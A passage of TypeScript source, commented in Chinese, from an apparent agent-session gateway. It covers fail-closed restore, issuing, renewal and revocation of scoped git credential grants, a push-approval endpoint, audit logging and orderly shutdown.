					const restored: { jti: string; e: GrantRegistryEntry }[] = [];
					if (!badShape) {
						for (const item of disk.active!) {
							if (!Array.isArray(item) || item.length !== 2) { badShape = true; break; }
							const [jti, e] = item as [string, Record<string, unknown>];
							const maxExpAt = capOf(e?.maxExpAt);
							const currentExpAt = capOf(e?.currentExpAt);
							if (Number.isNaN(maxExpAt) || Number.isNaN(currentExpAt) || typeof jti !== "string" || typeof e?.sessionId !== "string" || typeof e?.principal !== "string" || typeof e?.tenant !== "string" || typeof e?.repo !== "string" || typeof e?.aclVersion !== "number" || !Array.isArray(e?.jtis) || e.jtis.some((x) => typeof x !== "string")) {
								badShape = true;
								break;
							}
							restored.push({ jti, e: { sessionId: e.sessionId as string, principal: e.principal as string, tenant: e.tenant as string, repo: e.repo as string, aclVersion: e.aclVersion as number, jtis: new Set(e.jtis as string[]), maxExpAt, currentExpAt } });
						}
						for (const j of disk.revoked as unknown[]) {
							if (typeof j !== "string") { badShape = true; break; }
						}
					}
					if (badShape) {
						// 整批丢弃：不把半恢复 entry 留在内存；旧 epoch/grant 不凭空续签
						this.#gitGrantActive.clear();
						this.#gitGrantRevoked.clear();
						try { this.#audit.append({ kind: "error", sessionId: "system", actor: "system", summary: "git grants 登记文件损坏：整批丢弃，从空登记 fail-closed 开始" }); } catch { /* 构造期审计失败不阻塞 */ }
					} else {
						for (const { jti, e } of restored) this.#gitGrantActive.set(jti, e);
						for (const j of disk.revoked as string[]) this.#gitGrantRevoked.add(j);
					}
				}
			} catch {
				// JSON 解析失败：同上整批丢弃 fail-closed（不部分恢复）
				this.#gitGrantActive.clear();
				this.#gitGrantRevoked.clear();
				try { this.#audit.append({ kind: "error", sessionId: "system", actor: "system", summary: "git grants 登记文件解析失败：整批丢弃，从空登记 fail-closed 开始" }); } catch { /* 同上 */ }
			}
			try { this.#saveGitGrantRegistry(); } catch (err) {
				// 构造失败不留资源：审计 fd 已打开、锁已持有，先收掉再抛
				this.#audit.close();
				releaseGatewayLock(this.#lock);
				throw err;
			}
		}
		// S4c：production 缺 modelScopedKey 的态势留痕 —— 选择「明确记录」而非启动即拒，
		// 理由：网关侧感知不到 modelgw 是否 strictBudget，静态 token 仍是 modelgw 的合法
		// 认证面；硬失败只会打断既有 production 部署而不新增安全。§4.3 目标态在审计可见，
		// 供部署评审处置（fixed category，不透传配置原文）。
		if (cfg.mode === "production" && this.#modelScopedKey === undefined && (cfg.model !== undefined || cfg.wiring?.modelGatewayUrl !== undefined)) {
			this.#tryAudit({
				kind: "error",
				sessionId: "-",
				actor: "system",
				summary: "production 未配置 modelScopedKey：模型通道沿用静态代理 token（归属=modelgw defaultTeam），不符合 §4.3 会话 scoped 凭证目标态（固定类别留痕）",
			});
		}
		this.#pkceSecret = randomBytes(32);
		this.#csrfSecret = randomBytes(32);
		// R-Q50-3：活会话 grant 续签调度（配置 renewIntervalMs 才启用；可注入 timer）
		let wss: WebSocketServer | undefined;
		try {
			// R72：renew timer（ref 定时器）的 arm 与其后所有会抛错的加载/校验同缝进 try——
			// 构造失败的实例没有 close() 可调，抛错前必须拆除已 armed 的定时器并关闭 audit
			// 再重抛（抛错语义与消息不变）。真实事故：renew armed 450s + loadRevocations
			// 抛错 → ref 定时器拖住整个进程直至强杀。
			this.#startGitGrantRenewTimer();
			this.#loadRevocations();
			this.#loadSessions();
			// S3b：创建收据存储。先恢复（上次进程留下的未终态收据标 outcome_unknown：
			// 不当成功、不自动重做外部副作用），再启动 TTL 周期清理（只删收据，不碰活会话）。
			this.#receipts = new ReceiptStore(this.#stateRoot, this.#cfg.receiptTtlMs ?? DEFAULT_RECEIPT_TTL_MS);
			for (const stale of this.#receipts.recoverNonTerminal()) {
				this.#tryAudit({ kind: "session.create", sessionId: stale.sessionId, actor: stale.principalId, summary: `重启恢复：收据 ${stale.operationId} 未到终态，标记 outcome_unknown（不当成功、不自动重做外部副作用）` });
			}
			const receiptTtl = this.#cfg.receiptTtlMs ?? DEFAULT_RECEIPT_TTL_MS;
			this.#receiptSweeper = setInterval(() => {
				let removed = 0;
				try { removed = this.#receipts.sweepExpired(); } catch { /* 清理失败不中断，下轮重试 */ }
				if (removed > 0) this.#tryAudit({ kind: "session.create", sessionId: "-", actor: "system", summary: `TTL 清理 ${removed} 条过期创建收据（不影响活会话）` });
			}, Math.max(1_000, Math.min(60_000, Math.floor(receiptTtl / 2))));
			this.#receiptSweeper.unref();
			wss = new WebSocketServer({ noServer: true, maxPayload: this.#limits.maxInboundBytes });
			this.#wss = wss;
		} catch (err) {
			this.#stopGitGrantRenewTimer();
			if (this.#receiptSweeper) clearInterval(this.#receiptSweeper);
			try { wss?.close(); } catch { /* 未创建不遮原错误 */ }
			this.#audit.close();
			releaseGatewayLock(this.#lock); // S3a：构造失败不留锁
			throw err;
		}
		try {
			mkdirSync(cfg.workspaceRoot, { recursive: true });
		} catch (err) {
			// 同上：构造失败不留锁与已打开的审计 fd
			this.#audit.close();
			releaseGatewayLock(this.#lock);
			throw err;
		}

		// 任何异常都不能冲出事件回调：未捕获异常会打崩整个网关
		this.#http.on("request", (req, res) => {
			void this.#onRequest(req, res).catch(() => { if (!res.headersSent) res.writeHead(500).end("error"); else res.destroy(); });
		});
		this.#http.on("upgrade", (req, socket, head) => {
			socket.on("error", () => {});
			void this.#onUpgrade(req, socket, head).catch(() => reject(socket, 500, "Internal Server Error"));
		});

		// 空闲回收：没有它，会话与 pi 进程只增不减。
		// 间隔取 idleTimeoutMs 的一半（上限 30s）—— 固定 30s 的话，
		// 把 idleTimeoutMs 配成 5s 仍要等 30s 才回收，是意外行为
		const tick = Math.max(1_000, Math.min(30_000, Math.floor((cfg.idleTimeoutMs ?? 30 * 60_000) / 2)));
		this.#reaper = setInterval(() => {
			// 回调是 async：不接住的话一次拒绝就是未处理的 rejection
			void this.#reap().catch((err) => console.error("回收会话失败:", err));
		}, tick);
		this.#reaper.unref();
	}

	async listen(): Promise<number> {
		if (this.#cfg.mode === "production" && this.#cfg.backend instanceof DockerBackend) {
			const net = this.#cfg.backend.network;
			if (net !== "none") {
				// named network 不是能力证明：必须核验 Internal=true 且绑定真实使用的 network identity
				const verifiedId = await verifyDockerNetworkInternal(net);
				this.#cfg.backend.bindVerifiedNetwork(verifiedId);
			} else {
				this.#cfg.backend.bindVerifiedNetwork("none");
			}
		}
		// 回收上次运行遗留的容器：网关被 SIGKILL 时来不及走 cleanup，
		// --rm 只保证容器退出后删记录、不保证容器退出。按 label 扫，
		// 只动本网关自己的（gatewayId 默认带 hostname+pid）。
		const reaped = await this.#cfg.backend?.reapOrphans?.();
		if (reaped?.length) {
			this.#audit.append({
				kind: "session.end",
				sessionId: "-",
				actor: "system",
				summary: `启动时回收了 ${reaped.length} 个遗留容器`,
			});
		}
		// W16-r2：上次终止在写意图后、转 terminated 前崩溃/重启留下的 terminating
		// 意图 → 后台重试释放（删 Pod/PVC，删 PVC 前核验 session-id 注解）并转 terminated。
		this.#resumePendingTerminations();
		await new Promise<void>((resolve, reject) => {
			const onError = (err: Error) => {
				this.#http.removeListener("listening", onListen);
				reject(err);
			};
			const onListen = () => {
				this.#http.removeListener("error", onError);
				resolve();
			};
			this.#http.once("error", onError);
			this.#http.once("listening", onListen);
			this.#http.listen(this.#cfg.port, this.#cfg.host);
		});
		const addr = this.#http.address();
		return typeof addr === "object" && addr ? addr.port : this.#cfg.port;
	}

	// ── B2 scoped git grants：签发 / 吊销 / 登记持久化 / internal 快照 ──

	#saveGitGrantRegistry(): void {
		// 0600 tmp+rename 原子写（复用既有 revocations 模式）；先持久化可信状态再可观察成功
		const payload = {
			epoch: this.#gitGrantEpoch,
			active: [...this.#gitGrantActive.entries()].map(([jti, e]) => [jti, { ...e, jtis: [...e.jtis] }]),
			revoked: [...this.#gitGrantRevoked],
		};
		writeFileSync(this.#gitGrantFile + ".tmp", JSON.stringify(payload), { mode: 0o600 });
		renameSync(this.#gitGrantFile + ".tmp", this.#gitGrantFile);
		try { chmodSync(this.#gitGrantFile, 0o600); } catch {}
	}

	/** 签发一枚会话级 grant 并登记（jti 唯一；先持久化登记，再由调用方可观察 grant）。
	 * R-Q50-3：exp 不得越过可信 principal 有效期（entry.maxExpAt）。 */
	/** 初签（R55-B：直接接已验 identity.expiresAt，不从尚未登记的 #conns 倒查） */
	#issueGitGrant(sessionId: string, principal: string, tenant: string, repo: string, aclVersion: number, identityExpiry?: number): string {
		if (!this.#cfg.gitGrants) throw new Error("gitGrants 未配置，不能签发");
		const signed = this.#signGrantClaims(sessionId, principal, tenant, repo, aclVersion, identityExpiry ?? null);
		// A：初签事务——登记 + save 任一失败不发布 token（不留未知 authority）
		let entry = this.#gitGrantActive.get(sessionId);
		if (!entry) {
			entry = { sessionId, principal, tenant, repo, aclVersion, jtis: new Set(), maxExpAt: signed.cap, currentExpAt: signed.exp };
			this.#gitGrantActive.set(sessionId, entry);
		} else {
			// R59-④：existing entry（同 sessionId 重连/重启恢复）——本次已验同 owner cap/currentExp
			// 必须真提交（不保留已过期/过长旧 cap；collaborator 不借；不同 owner 不串）
			mergeIssueIntoEntry(entry, principal, signed);
		}
		entry.jtis.add(signed.jti);
		try {
			this.#saveGitGrantRegistry();
		} catch (err) {
			// 回滚初签登记：不留半登记 entry（无 revoked 新增——初签不 retire 旧）
			entry.jtis.delete(signed.jti);
			if (entry.jtis.size === 0) this.#gitGrantActive.delete(sessionId);
			throw err;
		}
		this.#scheduleNextRenew(); // R55-F：新 grant 后刷新最早 due
		return signed.token;
	}

	/** 共享 mint：scope 由部署面与签发参数同源推导（renew 不扩大）；exp 钻入 principal 有效期 */
	/**
	 * R55-A 纯化：只产出 {token,jti,exp,cap}——零登记零 save（登记事务在调用方：
	 * 初签 #issueGitGrant / 续签 #renewGitGrant 各自 commit）。
	 * R55-B：cap 由调用方显式传入（初签=已验 identity.expiresAt；续签=fresh 真实重认证）。
	 */
	#signGrantClaims(sessionId: string, principal: string, tenant: string, repo: string, aclVersion: number, capExpiry: number | null): { token: string; jti: string; exp: number; cap: number | null } {
		if (!this.#cfg.gitGrants) throw new Error("gitGrants 未配置，不能签发");
		const allowPush = this.#cfg.gitGrants.repos?.find((r) => r.name === repo)?.allowPush === true;
		const writeRefs = allowPush ? this.#cfg.gitGrants.writeRefs : [];
		const nowMs = this.#nowMs();
		const cap = capExpiry;
		const exp = computeGrantExpiry(nowMs, cap); // R55-B 同缝：min(15min,cap)/已过即拒
		const claims: GrantClaims & { epoch: string } = {
			v: 1,
			tenant,
			principal,
			session: sessionId,
			repo,
			caps: { read: true, write: allowPush, writeRefs },
			exp,
			jti: newGrantJti(),
			epoch: this.#gitGrantEpoch,
			aclVersion,
		};
		const token = signGrant(claims, this.#cfg.gitGrants.masterKey, nowMs);
		return { token, jti: claims.jti, exp, cap };
	}

	/** 可信 principal 有效期（ms epoch；取其在途连接的凭证 expiresAt）；无可靠来源返回 null */
	#principalExpiresAt(principal: string): number | null {
		if (this.#revoked.has(principal)) throw new Error("principal 已吊销，不能签发/续签 grant");
		let latest: number | null = null;
		for (const conn of this.#conns) {
			if (conn.revoked || conn.closed) continue;
			const p = conn.principal;
			if (p && `${p.issuer}|${p.subject}` === principal) {
				latest = latest === null ? conn.expiresAt : Math.max(latest, conn.expiresAt);
			}
		}
		return latest; // 无在途连接（如 renew 时已断开重连中）：不虚构有效期，仅受吊销检查约束
	}

	#revokeJti(jti: string): void {
		this.#gitGrantRevoked.add(jti);
	}

	/**
	 * 撤销 + 持久化（H3 语义）：先同步改内存（不可逆撤销），再一次 fallible 保存。
	 * 保存失败不回滚内存撤销（撤销优先）；调用方收到 throw 自行决定审计/重试，
	 * 不得静默装成功。返回实际写入是否成功。
	 */
	/**
	 * 只内存撤（R55-C logout 事务步 ①）：jtis 全进 revoked、active 删除——不 save；
	 * 调用方在全部目标撤完后一次 save。已被 revokeGitGrantSession 外部使用时同语义。
	 */
	#revokeGitGrantSessionInMemory(sessionId: string): void {
		const entry = this.#gitGrantActive.get(sessionId);
		if (!entry) return; // 已无 active entry：revoked tombstones 由任意一次成功 save 落盘
		for (const j of entry.jtis) this.#gitGrantRevoked.add(j);
		this.#gitGrantActive.delete(sessionId);
	}

	#revokeGitGrantSession(sessionId: string): void {
		const entry = this.#gitGrantActive.get(sessionId);
		if (!entry) return;
		for (const j of entry.jtis) this.#gitGrantRevoked.add(j);
		this.#gitGrantActive.delete(sessionId);
		this.#saveGitGrantRegistry(); // fallible：失败 throw 向上，不吞
	}

	/**
	 * R55-C 重试入口：save 失败的 logout sid——revoked tombstones 已在内存，任意一次
	 * 成功 save 即落盘；成功后清除 pending 与映射（take），不还原 revoked。失败保留待重试。
	 */
	/**
	 * R57-5 重试入口扩展（R59-⑥：明确 outcome，不吞错误装失败报告）：同时覆盖 git
	 * revoked tombstones 与 browser snapshot（独立尝试，任一失败保留可重试状态；
	 * active entry 已删/cookie 已丢不影响补盘）。#reap 在任何 await 前调用（即使
	 * gitGrants 未配置也覆盖 browser）；close 前最后调用；返回实际落盘结果。
	 */
	#flushPendingLogoutPersistence(): { gitOk: boolean; browserOk: boolean; remaining: number } {
		if (this.#pendingLogoutPersistence.size === 0) return { gitOk: true, browserOk: true, remaining: 0 };
		let gitOk = true;
		if (this.#cfg.gitGrants) {
			try { this.#saveGitGrantRegistry(); } catch { gitOk = false; }
		}
		let browserOk = true;
		try { this.#saveSessions(); } catch { browserOk = false; } // browser snapshot 补盘（R57-5）
		if (!gitOk || !browserOk) return { gitOk, browserOk, remaining: this.#pendingLogoutPersistence.size }; // 任一失败：保留 pending（disk unknown 如实）
		for (const sid of [...this.#pendingLogoutPersistence]) {
			takeSessionsForBrowserSid(this.#gitGrantSessionsByBrowserSid, sid);
			this.#pendingLogoutPersistence.delete(sid);
		}
		return { gitOk, browserOk, remaining: 0 };
	}

	#revokeGitGrantPrincipal(principalId: string): void {
		// H3：先撤全部内存目标，再一次 fallible 保存（不逐个 save 让部分失败留半撤销态）
		const targets = [...this.#gitGrantActive.entries()].filter(([, e]) => e.principal === principalId);
		if (targets.length === 0) return;
		for (const [sessionId] of targets) {
			const entry = this.#gitGrantActive.get(sessionId);
			if (!entry) continue;
			for (const j of entry.jtis) this.#gitGrantRevoked.add(j);
			this.#gitGrantActive.delete(sessionId);
		}
		this.#saveGitGrantRegistry();
	}

	#revokeGitGrantAll(): void {
		// H3：内存撤全部，单次 fallible 保存（非逐个 save）
		if (this.#gitGrantActive.size === 0) return;
		for (const entry of this.#gitGrantActive.values()) {
			for (const j of entry.jtis) this.#gitGrantRevoked.add(j);
		}
		this.#gitGrantActive.clear();
		this.#saveGitGrantRegistry();
	}

	/** /internal/git/registry 快照（仅内网受信消费；internalToken 仅 header） */
	#gitRegistrySnapshot(): { epoch: string; activeSessions: Record<string, { principal: string; tenant: string; repo: string; aclVersion: number }>; revokedJtis: string[] } {
		const activeSessions: Record<string, { principal: string; tenant: string; repo: string; aclVersion: number }> = {};
		for (const e of this.#gitGrantActive.values()) {
			activeSessions[e.sessionId] = { principal: e.principal, tenant: e.tenant, repo: e.repo, aclVersion: e.aclVersion };
		}
		return { epoch: this.#gitGrantEpoch, activeSessions, revokedJtis: [...this.#gitGrantRevoked] };
	}

	/** W22：push 审批通道端点（POST JSON，有界读体）。未知会话/形状非法/registry 未启用 →
	 * 固定类别 4xx（gitproxy 侧一律视为通道不可用/无匹配 → fail-closed 硬拒）。 */
	async #pushApprovalsRoute(req: IncomingMessage, res: ServerResponse, url: URL): Promise<void> {
		const fail = (status: number, body: string): void => {
			if (!res.headersSent) res.writeHead(status, { "content-type": "text/plain" });
			res.end(body);
		};
		if (!this.#cfg.gitGrants || !this.#pushApprovalRegistry) { fail(404, "not found"); return; }
		const authz = req.headers.authorization;
		const bearer = typeof authz === "string" && authz.startsWith("Bearer ") ? authz.slice(7) : null;
		if (url.searchParams.size > 0) { fail(403, "forbidden"); return; }
		if (!bearer || bearer !== this.#cfg.gitGrants.internalToken) { fail(401, "unauthorized"); return; }
		if (req.method !== "POST") { fail(405, "method not allowed"); return; }
		// 有界读体（边读边计数，超限即毁流；refs ≤50 + paths ≤200 的 JSON 远低于此值）
		const BODY_MAX_BYTES = 1024 * 1024;
		let raw: string;
		try {
			const parts: Buffer[] = [];
			let size = 0;
			for await (const chunk of req) {
				size += chunk.length;
				if (size > BODY_MAX_BYTES) { req.destroy(); fail(413, "body too large"); return; }
				parts.push(Buffer.from(chunk));
			}
			raw = Buffer.concat(parts).toString("utf8");
		} catch {
			fail(400, "bad request");
			return;
		}
		let parsed: unknown;
		try { parsed = JSON.parse(raw); } catch { fail(400, "bad json"); return; }
		if (parsed === null || typeof parsed !== "object" || Array.isArray(parsed)) { fail(400, "bad shape"); return; }
		const body = parsed as Record<string, unknown>;
		if (body.op !== "request" && body.op !== "consume") { fail(400, "bad op"); return; }
		const isConsumePath = url.pathname.endsWith("/consume");
		if ((body.op === "request") === isConsumePath) { fail(400, "op 与端点不一致"); return; }
		let facts;
		try { facts = validatePushApprovalFacts(body.facts); } catch (err) {
			fail(400, `bad facts: ${err instanceof Error ? err.message : "形状非法"}`);
			return;
		}
		const registry = this.#pushApprovalRegistry;
		// 会话身份由网关服务端解析：登记条目必须存在且与 facts.repo 一致（principal/tenant/
		// aclVersion/requester 全部取服务端值，通道调用方不可自报）
		const entry = this.#gitGrantActive.get(facts.sessionId);
		const owner = this.#owners.get(facts.sessionId);
		if (!entry || entry.repo !== facts.repo || owner === undefined) { fail(403, "unknown session"); return; }
		try {
			if (body.op === "request") {
				const record = registry.create({
					...facts,
					principal: entry.principal,
					tenant: entry.tenant,
					requester: owner,
					requesterPrincipal: entry.principal,
					aclVersion: entry.aclVersion,
				});
				res.writeHead(200, { "content-type": "application/json" });
				res.end(JSON.stringify({ approvalId: record.id, expiresAt: record.expiresAt }));
				return;
			}
			// consume：当前权威值（登记 aclVersion + 鲜取 policy 哈希）参与匹配，任一变化 → 不匹配
			const currentPolicyHash = createHash("sha256").update(readFileSync(this.#cfg.policyFile, "utf8")).digest("hex");
			const consumed = registry.consume(facts, { policyHash: currentPolicyHash, aclVersion: entry.aclVersion });
			res.writeHead(200, { "content-type": "application/json" });
			res.end(JSON.stringify(consumed
				? { consumed: true, approvalId: consumed.id, approver: consumed.approver ?? "", expiresAt: consumed.expiresAt, paths: consumed.paths }
				: { consumed: false }));
		} catch {
			// 创建/消费的意外异常（含 policy 文件读取失败、审计阻断）：一律按失败收束，
			// gitproxy 侧视为通道不可用/无匹配 → fail-closed
			fail(500, "approval registry error");
		}
	}

	// ── R-Q50-3：活会话 grant 续签（renew）──
	// 同活 session 按 ≤15min 新 jti 续签/旧 jti 退役（≤pollMs 生效）；原 scope 不扩大
	// （repo/caps 与签发同源重推导）；可信存续检查；persist 先于投递；投递失败撤销新
	// jti 且不虚报；后台长活动会话也真有触发（专有 timer，可注入以写纯 fake 控制）。

	#startGitGrantRenewTimer(): void {
		const g = this.#cfg.gitGrants;
		if (!g) return;
		// R-Q52-4：可选 + 安全缺省 TTL/2；显式提供时校验正整数 ≤15min。
		// R55-F：effective interval = min(configured/default, TTL/2)；实际 fire 点由
		// #scheduleNextRenew 按当前活 entry 最早可工作时点提前（签发/续签后刷新）。
		const configured = g.renewIntervalMs;
		if (configured !== undefined && (typeof configured !== "number" || !Number.isSafeInteger(configured) || configured <= 0 || configured > 15 * 60 * 1000)) {
			throw new Error("gitGrants.renewIntervalMs 必须为 1..900000 的正整数（renew 调度）");
		}
		this.#renewMaxIntervalMs = Math.min(configured ?? DEFAULT_RENEW_INTERVAL_MS, Math.floor((15 * 60 * 1000) / 2));
		this.#scheduleNextRenew();
	}

	/** R55-F：按当前活 entry 最早可工作时点 arm timer（不 zero spin：下限 250ms；
	 * 近到期项排 cap 到点 revoke 一次即删，不 spin）；签发/续签成功后刷新最早 due。 */
	#scheduleNextRenew(): void {
		const g = this.#cfg.gitGrants;
		if (!g) return;
		const delay = computeNextRenewDelayMs([...this.#gitGrantActive.values()], this.#nowMs(), this.#renewMaxIntervalMs);
		// R59-⑤：owned timer 生命周期移交同缝纯类（同步重入 fail-closed/单次 inline 恰一
		// slot/close-during-arm 不补写/配对 clear）；hook 非法时固定审计（不 spin）。
		const outcome = this.#renewTimer.arm(delay, this.#renewFireOnce, {
			setTimeoutImpl: g.timerImpl ?? ((fn: () => void, ms: number) => setTimeout(fn, ms)),
			clearTimeoutImpl: (t: unknown): void => { (g.clearTimerImpl ?? ((x: NodeJS.Timeout) => clearTimeout(x)))(t as NodeJS.Timeout); },
			closed: (): boolean => this.#closed,
		});
		if (outcome === "failed-illegal-hook") {
			try { this.#audit.append({ kind: "error", sessionId: "system", actor: "system", summary: "git grant renew timer hook 同步重入非法（fail-closed 停止调度；固定类别）" }); } catch { /* 审计失败不抛 */ }
		}
	}

	#renewFireOnce = (): void => {
		try {
			this.#renewDue();
		} catch {
			try { this.#audit.append({ kind: "error", sessionId: "system", actor: "system", summary: "git grant 续签失败（固定类别）" }); } catch { /* 定时器内审计失败不再抛 */ }
		} finally {
			this.#scheduleNextRenew(); // 重新计算（#closed 下 OwnedRenewTimer 不 rearm）
		}
	}

	#stopGitGrantRenewTimer(): void {
		this.#renewTimer.stop(); // R59-⑤：配对 clear 委托 owned timer（单 slot）
	}

	/** 一轮续签：对每个 active entry 检查可信存续，存活则轮换 jti（persist 先于投递） */
	#renewDue(): void {
		for (const [sessionId, entry] of [...this.#gitGrantActive.entries()]) {
			try {
				this.#renewGitGrant(sessionId, entry);
			} catch {
				// 单会话续签失败不阻断其余；固定类别审计可见（不静默）
				try { this.#audit.append({ kind: "error", sessionId, actor: entry.principal, summary: "git grant 续签失败（固定类别）" }); } catch { /* 保留首个错误 */ }
			}
		}
	}

	#renewGitGrant(sessionId: string, entry: GrantRegistryEntry): void {
		// R55-B：fresh 判定放 revoke **之前**——同 principal 的可信重认证（#conns 内精确
		// principal 匹配，不借他人 expiry）先更新 captured，再决策；合法再认证能继续，
		// 不硬 15min 全 session 寿命。
		const freshExpiry = this.#principalExpiresAt(entry.principal);
		if (freshExpiry !== null && (entry.maxExpAt === null || entry.maxExpAt === undefined || freshExpiry > entry.maxExpAt)) {
			entry.maxExpAt = freshExpiry;
		}
		// 可信存续决策（R-Q52-3 同缝纯函数 decideRenew）：会话死/principal 吊销 → skip；
		// captured 有效期已到 → 撤旧；近到期 → skip（自然失效，不 phantom 永续）。
		const session = this.#sessions.get(sessionId);
		const decision = decideRenew(entry, this.#nowMs(), !!(session && session.alive), this.#revoked.has(entry.principal));
		if (decision.action === "skip") return;
		if (decision.action === "revoke-and-skip") {
			this.#revokeGitGrantSession(sessionId);
			return;
		}
		// R55-A 轮换事务：previous 在**纯 mint 前**捕获（绝不含 newJti）；登记一次 commit；
		// save 先于投递；save/writer 失败 → new 不可用、旧集回滚、本次新增 revocation 还原。
		const previous = new Set(entry.jtis);
		const oldCurrentExpAt = entry.currentExpAt; // R57-3：回滚时恢复（旧 token 活到旧 exp，调度不得按新 exp 错配）
		const signed = this.#signGrantClaims(sessionId, entry.principal, entry.tenant, entry.repo, entry.aclVersion, entry.maxExpAt ?? null);
		const plan = planRotation(entry.jtis, (j) => this.#gitGrantRevoked.has(j), signed.jti);
		try {
			applyRotation(entry, this.#gitGrantRevoked, plan);
			entry.maxExpAt = signed.cap ?? entry.maxExpAt ?? null;
			entry.currentExpAt = signed.exp;
			this.#saveGitGrantRegistry(); // persist 先于投递
			const home = join(this.#cfg.workspaceRoot, ".homes", sessionId);
			writeGitCredentialConfig(home, { ...(this.#cfg.wiring ?? { proxyToken: "" }), gitProxyToken: signed.token, authorEmail: this.#owners.get(sessionId) });
		} catch (err) {
			// new 不可用：无论回滚是否成功，newJti 本身进 revoked（writer 失败时 new 已登记过）
			retireUndeliveredNew(this.#gitGrantRevoked, plan);
			rollbackRotation(entry, this.#gitGrantRevoked, plan);
			entry.currentExpAt = oldCurrentExpAt; // R57-3：旧 token 活到旧 exp——下一调度按旧 exp 算，不错配
			try { this.#saveGitGrantRegistry(); } catch {
				try { this.#audit.append({ kind: "error", sessionId, actor: entry.principal, summary: "git grant 续签回滚保存失败（磁盘状态 unknown，固定类别）" }); } catch { /* 审计也失败 */ }
			}
			throw err;
		}
		// R57-4：投递**成功后**的补盘/调度异常不误作未投递回滚（new 已真实生效）
		try { this.#flushPendingLogoutPersistence(); } catch { /* 固定类别已由 flush 内部审计 */ }
		try { this.#scheduleNextRenew(); } catch {
			try { this.#audit.append({ kind: "error", sessionId, actor: entry.principal, summary: "git grant 续签后调度刷新失败（固定类别）" }); } catch { /* 审计也失败 */ }
		}
	}

	/** R74：owner 在途连接的服务端验证 principal（生产 authorizeResource/resolveScope 判定用；demo 无 principal） */
	#livePrincipal(actor: string): Principal | undefined {
		for (const c of this.#conns) {
			if (c.actor === actor && !c.closed && !c.revoked && c.principal) return c.principal;
		}
		return undefined;
	}

	/** R74（方案 a）：acl 变更撤销后的合法补救——以新 aclVersion 重签并投递（renew 同缝事务：
	 * plan/apply/save 先于投递 → writeGitCredentialConfig；save/writer 失败回滚
	 * retireUndeliveredNew/rollbackRotation——旧不复活、新不可用），失败抛出由回调侧
	 * 固定类别审计。调用前提：旧 jti 已全撤销并持久化、会话存活、owner 已过授权判定。 */
	#remintGitGrant(sessionId: string, owner: string, scope: { principal: string; tenant: string; repo: string; maxExpAt: number | null }, aclVersion: number): void {
		if (!this.#cfg.gitGrants) throw new Error("gitGrants 未配置，不能签发");
		let entry = this.#gitGrantActive.get(sessionId);
		const freshEntry = !entry;
		if (!entry) {
			// R74-v4：撤销后新建的 entry 必须登记回 map——否则快照里无该会话，代理永不放行
			//（真实缺陷：签发+写 HOME 成功但 registry 无 session）。
			entry = { sessionId, principal: scope.principal, tenant: scope.tenant, repo: scope.repo, aclVersion, jtis: new Set(), maxExpAt: scope.maxExpAt, currentExpAt: 0 };
			this.#gitGrantActive.set(sessionId, entry);
		} else {
			entry.aclVersion = aclVersion;
		}
		const oldCurrentExpAt = entry.currentExpAt;
		const signed = this.#signGrantClaims(sessionId, entry.principal, entry.tenant, entry.repo, aclVersion, entry.maxExpAt ?? null);
		const plan = planRotation(entry.jtis, (j) => this.#gitGrantRevoked.has(j), signed.jti);
		try {
			applyRotation(entry, this.#gitGrantRevoked, plan);
			entry.maxExpAt = signed.cap ?? entry.maxExpAt ?? null;
			entry.currentExpAt = signed.exp;
			this.#saveGitGrantRegistry(); // persist 先于投递
			const home = join(this.#cfg.workspaceRoot, ".homes", sessionId);
			writeGitCredentialConfig(home, { ...(this.#cfg.wiring ?? { proxyToken: "" }), gitProxyToken: signed.token, authorEmail: this.#owners.get(sessionId) });
		} catch (err) {
			retireUndeliveredNew(this.#gitGrantRevoked, plan);
			rollbackRotation(entry, this.#gitGrantRevoked, plan);
			entry.currentExpAt = oldCurrentExpAt;
			if (freshEntry) this.#gitGrantActive.delete(sessionId); // 回滚连同移除：不留无 token 的半登记
			try { this.#saveGitGrantRegistry(); } catch {
				try { this.#audit.append({ kind: "error", sessionId, actor: entry.principal, summary: "git grant 重签回滚保存失败（磁盘状态 unknown，固定类别）" }); } catch { /* 审计也失败 */ }
			}
			throw err;
		}
		try { this.#flushPendingLogoutPersistence(); } catch { /* 固定类别已由 flush 内部审计 */ }
		try { this.#scheduleNextRenew(); } catch {
			try { this.#audit.append({ kind: "error", sessionId, actor: entry.principal, summary: "git grant 重签后调度刷新失败（固定类别）" }); } catch { /* 审计也失败 */ }
		}
	}

	#nowMs(): number {
		return Date.now();
	}

	/**
	 * S3a 有序关闭（handoff §3.3）：readiness 立即翻红 → 拒绝新升级与新 prompt/steer
	 * → 限时 drain（超时对仍在运行的任务写「未确定操作」审计，随后由 close 内
	 * session.stop 的 host.abort 收束）→ 复用 close() 逐项关 Harness/执行连接/沙箱、
	 * HTTP/WS、审计，最后释放 stateRoot 独占锁。任一项清理失败不中断其余项（close 语义）。
	 * 幂等：重复调用共享同一次关闭。drain 期间 abort/approve 仍被允许（操作安全取舍，见 ask）。
	 */
	shutdown(opts: { drainMs?: number } = {}): Promise<void> {
		this.#shutdownPromise ??= this.#shutdown(Math.max(0, opts.drainMs ?? 30_000));
		return this.#shutdownPromise;
	}

	async #shutdown(drainMs: number): Promise<void> {
		this.#draining = true; // /readyz 立即 503；升级与新任务在各自的门被拒
		clearInterval(this.#reaper); // drain 期间停止空闲回收并发；close 再清一次（幂等）
		const deadline = Date.now() + drainMs;
		while (Date.now() < deadline && this.#anyBusy()) {
			await new Promise((r) => setTimeout(r, Math.min(100, Math.max(1, deadline - Date.now()))));
		}
		if (this.#anyBusy()) {
			// drain 超时：逐个留下「未确定操作」审计后交给 close 收束（stop → host.abort）
			for (const [id, s] of this.#sessions) {
				if (!s.busy || !s.alive) continue;
				this.#tryAudit({
					kind: "error",
					sessionId: id,
					actor: this.#owners.get(id) ?? "system",
					summary: "关闭时未确定操作：drain 超时，运行中任务将被中止（固定类别）",
					verdict: "deny",
				});
			}
		}
		await this.close();
	}

	#anyBusy(): boolean {
		for (const s of this.#sessions.values()) {
			if (s.alive && s.busy) return true;
		}
		return false;
	}

	async close(): Promise<void> {
		// R59-⑥：close 前**最后重试** pending logout 持久化（browser+git 独立尝试；
		// 任一失败保留 unknown 且计入 close 非成功——不吞不装 durable）。
		this.#flushPendingLogoutPersistence();
		// B2：先内存撤全部 grant，再一次 fallible 持久化（H3：失败收集不吞，
		// 其余 finalizers 独立执行，最终非零/unknown——不装成功）
		let grantSaveErr: unknown = null;
		if (this.#cfg.gitGrants) {
			try { this.#revokeGitGrantAll(); } catch (err) { grantSaveErr = err; }
		}
		if (this.#pendingLogoutPersistence.size > 0) {
			// 重试后仍有残留：磁盘 unknown（不称 durable），计入 close 非成功
